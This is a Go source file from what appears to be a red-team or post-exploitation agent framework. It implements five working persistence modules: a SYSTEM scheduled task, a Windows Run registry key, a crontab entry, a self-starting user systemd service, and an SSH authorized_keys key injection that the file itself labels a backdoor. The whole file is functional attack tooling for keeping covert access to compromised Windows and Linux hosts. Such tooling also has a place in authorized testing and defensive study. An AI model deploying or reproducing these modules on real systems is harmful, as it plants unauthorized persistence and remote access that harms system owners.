package persist

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"

	"holoflux/core"
)

func init() {
	core.Register(&WinSchtask{})
	core.Register(&WinRegistry{})
	core.Register(&LinCron{})
	core.Register(&LinSystemd{})
	core.Register(&LinSSHKey{})
}

// ── helpers ─────────────────────────────────────────────────────────────────

func getOpt(args map[string]string, key, fallback string) string {
	if v, ok := args[key]; ok && v != "" {
		return v
	}
	return fallback
}

func requireOpt(args map[string]string, key string) (string, error) {
	if v, ok := args[key]; ok && v != "" {
		return v, nil
	}
	return "", fmt.Errorf("required option %s not set", key)
}

func run(name string, args ...string) (string, error) {
	out, err := exec.Command(name, args...).CombinedOutput()
	return strings.TrimSpace(string(out)), err
}

// ═══════════════════════════════════════════════════════════════════════════
// 1. WinSchtask — Windows scheduled task persistence
// ═══════════════════════════════════════════════════════════════════════════

type WinSchtask struct {
	ctx      *core.AgentContext
	taskName string
}

func (w *WinSchtask) Name() string              { return "win_schtask" }
func (w *WinSchtask) Category() string           { return "persist" }
func (w *WinSchtask) Tags() []string             { return []string{"persist", "windows"} }
func (w *WinSchtask) Platform() []string         { return []string{"windows"} }
func (w *WinSchtask) RequiresPrivilege() string  { return "admin" }
func (w *WinSchtask) RiskLevel() int             { return 2 }
func (w *WinSchtask) Dependencies() []string     { return nil }

func (w *WinSchtask) Options() []core.Option {
	return []core.Option{
		{Name: "TASK_NAME", Type: "string", Required: true, Description: "scheduled task name"},
		{Name: "COMMAND", Type: "string", Required: true, Description: "command to execute"},
		{Name: "TRIGGER", Type: "string", Default: "onlogon", Description: "trigger: onlogon, onstart, daily, etc."},
	}
}

func (w *WinSchtask) Init(ctx *core.AgentContext) error {
	w.ctx = ctx
	return nil
}

func (w *WinSchtask) Execute(args map[string]string) (core.Result, error) {
	if runtime.GOOS != "windows" {
		return core.Result{Error: "win_schtask: windows only"}, nil
	}
	name, err := requireOpt(args, "TASK_NAME")
	if err != nil {
		return core.Result{}, err
	}
	cmd, err := requireOpt(args, "COMMAND")
	if err != nil {
		return core.Result{}, err
	}
	trigger := getOpt(args, "TRIGGER", "onlogon")
	w.taskName = name

	out, err := run("schtasks", "/create",
		"/tn", name,
		"/tr", cmd,
		"/sc", trigger,
		"/ru", "SYSTEM",
		"/f")
	if err != nil {
		return core.Result{Error: fmt.Sprintf("schtasks create failed: %s — %v", out, err)}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("scheduled task %q created (trigger=%s)\n%s", name, trigger, out)}, nil
}

func (w *WinSchtask) Cleanup() error {
	if w.taskName == "" {
		return nil
	}
	_, err := run("schtasks", "/delete", "/tn", w.taskName, "/f")
	return err
}

// ═══════════════════════════════════════════════════════════════════════════
// 2. WinRegistry — Run key persistence (Windows)
// ═══════════════════════════════════════════════════════════════════════════

type WinRegistry struct {
	ctx     *core.AgentContext
	keyPath string
	keyName string
}

func (w *WinRegistry) Name() string              { return "win_registry" }
func (w *WinRegistry) Category() string           { return "persist" }
func (w *WinRegistry) Tags() []string             { return []string{"persist", "windows"} }
func (w *WinRegistry) Platform() []string         { return []string{"windows"} }
func (w *WinRegistry) RequiresPrivilege() string  { return "none" }
func (w *WinRegistry) RiskLevel() int             { return 2 }
func (w *WinRegistry) Dependencies() []string     { return nil }

func (w *WinRegistry) Options() []core.Option {
	return []core.Option{
		{Name: "KEY_NAME", Type: "string", Required: true, Description: "registry value name"},
		{Name: "COMMAND", Type: "string", Required: true, Description: "command to persist"},
	}
}

func (w *WinRegistry) Init(ctx *core.AgentContext) error {
	w.ctx = ctx
	w.keyPath = `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
	return nil
}

func (w *WinRegistry) Execute(args map[string]string) (core.Result, error) {
	if runtime.GOOS != "windows" {
		return core.Result{Error: "win_registry: windows only"}, nil
	}
	name, err := requireOpt(args, "KEY_NAME")
	if err != nil {
		return core.Result{}, err
	}
	cmd, err := requireOpt(args, "COMMAND")
	if err != nil {
		return core.Result{}, err
	}
	w.keyName = name

	out, err := run("reg", "add", w.keyPath,
		"/v", name,
		"/t", "REG_SZ",
		"/d", cmd,
		"/f")
	if err != nil {
		return core.Result{Error: fmt.Sprintf("reg add failed: %s — %v", out, err)}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("registry run key %q set to %q\n%s", name, cmd, out)}, nil
}

func (w *WinRegistry) Cleanup() error {
	if w.keyName == "" {
		return nil
	}
	_, err := run("reg", "delete", w.keyPath, "/v", w.keyName, "/f")
	return err
}

// ═══════════════════════════════════════════════════════════════════════════
// 3. LinCron — Crontab persistence (Linux)
// ═══════════════════════════════════════════════════════════════════════════

type LinCron struct {
	ctx     *core.AgentContext
	cronLine string
}

func (c *LinCron) Name() string              { return "lin_cron" }
func (c *LinCron) Category() string           { return "persist" }
func (c *LinCron) Tags() []string             { return []string{"persist", "linux"} }
func (c *LinCron) Platform() []string         { return []string{"linux"} }
func (c *LinCron) RequiresPrivilege() string  { return "none" }
func (c *LinCron) RiskLevel() int             { return 2 }
func (c *LinCron) Dependencies() []string     { return nil }

func (c *LinCron) Options() []core.Option {
	return []core.Option{
		{Name: "SCHEDULE", Type: "string", Default: "*/5 * * * *", Description: "cron schedule expression"},
		{Name: "COMMAND", Type: "string", Required: true, Description: "command to run"},
	}
}

func (c *LinCron) Init(ctx *core.AgentContext) error {
	c.ctx = ctx
	return nil
}

func (c *LinCron) Execute(args map[string]string) (core.Result, error) {
	if runtime.GOOS != "linux" {
		return core.Result{Error: "lin_cron: linux only"}, nil
	}
	cmd, err := requireOpt(args, "COMMAND")
	if err != nil {
		return core.Result{}, err
	}
	schedule := getOpt(args, "SCHEDULE", "*/5 * * * *")
	c.cronLine = fmt.Sprintf("%s %s", schedule, cmd)

	// (crontab -l 2>/dev/null; echo "LINE") | crontab -
	shell := fmt.Sprintf(`(crontab -l 2>/dev/null; echo "%s") | crontab -`, c.cronLine)
	out, err := run("bash", "-c", shell)
	if err != nil {
		return core.Result{Error: fmt.Sprintf("crontab install failed: %s — %v", out, err)}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("cron entry added: %s\n%s", c.cronLine, out)}, nil
}

func (c *LinCron) Cleanup() error {
	if c.cronLine == "" {
		return nil
	}
	// Remove the exact line from crontab
	shell := fmt.Sprintf(`crontab -l 2>/dev/null | grep -vF "%s" | crontab -`, c.cronLine)
	_, err := run("bash", "-c", shell)
	return err
}

// ═══════════════════════════════════════════════════════════════════════════
// 4. LinSystemd — User systemd service persistence (Linux)
// ═══════════════════════════════════════════════════════════════════════════

type LinSystemd struct {
	ctx         *core.AgentContext
	serviceName string
	unitPath    string
}

func (s *LinSystemd) Name() string              { return "lin_systemd" }
func (s *LinSystemd) Category() string           { return "persist" }
func (s *LinSystemd) Tags() []string             { return []string{"persist", "linux"} }
func (s *LinSystemd) Platform() []string         { return []string{"linux"} }
func (s *LinSystemd) RequiresPrivilege() string  { return "none" }
func (s *LinSystemd) RiskLevel() int             { return 2 }
func (s *LinSystemd) Dependencies() []string     { return nil }

func (s *LinSystemd) Options() []core.Option {
	return []core.Option{
		{Name: "SERVICE_NAME", Type: "string", Required: true, Description: "systemd unit name (without .service)"},
		{Name: "COMMAND", Type: "string", Required: true, Description: "ExecStart command (full path)"},
	}
}

func (s *LinSystemd) Init(ctx *core.AgentContext) error {
	s.ctx = ctx
	return nil
}

func (s *LinSystemd) Execute(args map[string]string) (core.Result, error) {
	if runtime.GOOS != "linux" {
		return core.Result{Error: "lin_systemd: linux only"}, nil
	}
	name, err := requireOpt(args, "SERVICE_NAME")
	if err != nil {
		return core.Result{}, err
	}
	cmd, err := requireOpt(args, "COMMAND")
	if err != nil {
		return core.Result{}, err
	}
	s.serviceName = name

	home, err := os.UserHomeDir()
	if err != nil {
		return core.Result{}, fmt.Errorf("cannot determine home dir: %w", err)
	}

	unitDir := filepath.Join(home, ".config", "systemd", "user")
	if err := os.MkdirAll(unitDir, 0755); err != nil {
		return core.Result{}, fmt.Errorf("mkdir %s: %w", unitDir, err)
	}

	s.unitPath = filepath.Join(unitDir, name+".service")
	unit := fmt.Sprintf(`[Unit]
Description=%s persistence service

[Service]
Type=simple
ExecStart=%s
Restart=on-failure

[Install]
WantedBy=default.target
`, name, cmd)

	if err := os.WriteFile(s.unitPath, []byte(unit), 0644); err != nil {
		return core.Result{}, fmt.Errorf("write unit file: %w", err)
	}

	// daemon-reload + enable + start
	var sb strings.Builder
	if out, err := run("systemctl", "--user", "daemon-reload"); err != nil {
		sb.WriteString(fmt.Sprintf("daemon-reload warning: %s\n", out))
	}
	if out, err := run("systemctl", "--user", "enable", name+".service"); err != nil {
		return core.Result{Error: fmt.Sprintf("enable failed: %s — %v", out, err)}, nil
	} else {
		sb.WriteString(out + "\n")
	}
	if out, err := run("systemctl", "--user", "start", name+".service"); err != nil {
		return core.Result{Error: fmt.Sprintf("start failed: %s — %v", out, err)}, nil
	} else {
		sb.WriteString(out + "\n")
	}

	return core.Result{
		Success: true,
		Output:  fmt.Sprintf("systemd user service %q installed at %s\n%s", name, s.unitPath, sb.String()),
	}, nil
}

func (s *LinSystemd) Cleanup() error {
	if s.serviceName == "" {
		return nil
	}
	svc := s.serviceName + ".service"
	run("systemctl", "--user", "stop", svc)
	run("systemctl", "--user", "disable", svc)
	run("systemctl", "--user", "daemon-reload")
	if s.unitPath != "" {
		os.Remove(s.unitPath)
	}
	return nil
}

// ═══════════════════════════════════════════════════════════════════════════
// 5. LinSSHKey — SSH authorized_keys backdoor (Linux)
// ═══════════════════════════════════════════════════════════════════════════

type LinSSHKey struct {
	ctx       *core.AgentContext
	publicKey string
	authFile  string
}

func (k *LinSSHKey) Name() string              { return "lin_sshkey" }
func (k *LinSSHKey) Category() string           { return "persist" }
func (k *LinSSHKey) Tags() []string             { return []string{"persist", "linux", "ssh"} }
func (k *LinSSHKey) Platform() []string         { return []string{"linux"} }
func (k *LinSSHKey) RequiresPrivilege() string  { return "none" }
func (k *LinSSHKey) RiskLevel() int             { return 2 }
func (k *LinSSHKey) Dependencies() []string     { return nil }

func (k *LinSSHKey) Options() []core.Option {
	return []core.Option{
		{Name: "PUBLIC_KEY", Type: "string", Required: true, Description: "SSH public key to inject (full line)"},
	}
}

func (k *LinSSHKey) Init(ctx *core.AgentContext) error {
	k.ctx = ctx
	return nil
}

func (k *LinSSHKey) Execute(args map[string]string) (core.Result, error) {
	if runtime.GOOS != "linux" {
		return core.Result{Error: "lin_sshkey: linux only"}, nil
	}
	pubkey, err := requireOpt(args, "PUBLIC_KEY")
	if err != nil {
		return core.Result{}, err
	}
	k.publicKey = strings.TrimSpace(pubkey)

	home, err := os.UserHomeDir()
	if err != nil {
		return core.Result{}, fmt.Errorf("cannot determine home dir: %w", err)
	}

	sshDir := filepath.Join(home, ".ssh")
	if err := os.MkdirAll(sshDir, 0700); err != nil {
		return core.Result{}, fmt.Errorf("mkdir %s: %w", sshDir, err)
	}

	k.authFile = filepath.Join(sshDir, "authorized_keys")

	// Check if key already present
	if existing, err := os.ReadFile(k.authFile); err == nil {
		if strings.Contains(string(existing), k.publicKey) {
			return core.Result{Success: true, Output: "key already present in authorized_keys"}, nil
		}
	}

	f, err := os.OpenFile(k.authFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0600)
	if err != nil {
		return core.Result{}, fmt.Errorf("open authorized_keys: %w", err)
	}
	defer f.Close()

	if _, err := fmt.Fprintf(f, "\n%s\n", k.publicKey); err != nil {
		return core.Result{}, fmt.Errorf("write key: %w", err)
	}

	return core.Result{
		Success: true,
		Output:  fmt.Sprintf("public key appended to %s", k.authFile),
	}, nil
}

func (k *LinSSHKey) Cleanup() error {
	if k.publicKey == "" || k.authFile == "" {
		return nil
	}
	data, err := os.ReadFile(k.authFile)
	if err != nil {
		return err
	}
	lines := strings.Split(string(data), "\n")
	var kept []string
	for _, line := range lines {
		if strings.TrimSpace(line) != k.publicKey {
			kept = append(kept, line)
		}
	}
	return os.WriteFile(k.authFile, []byte(strings.Join(kept, "\n")), 0600)
}
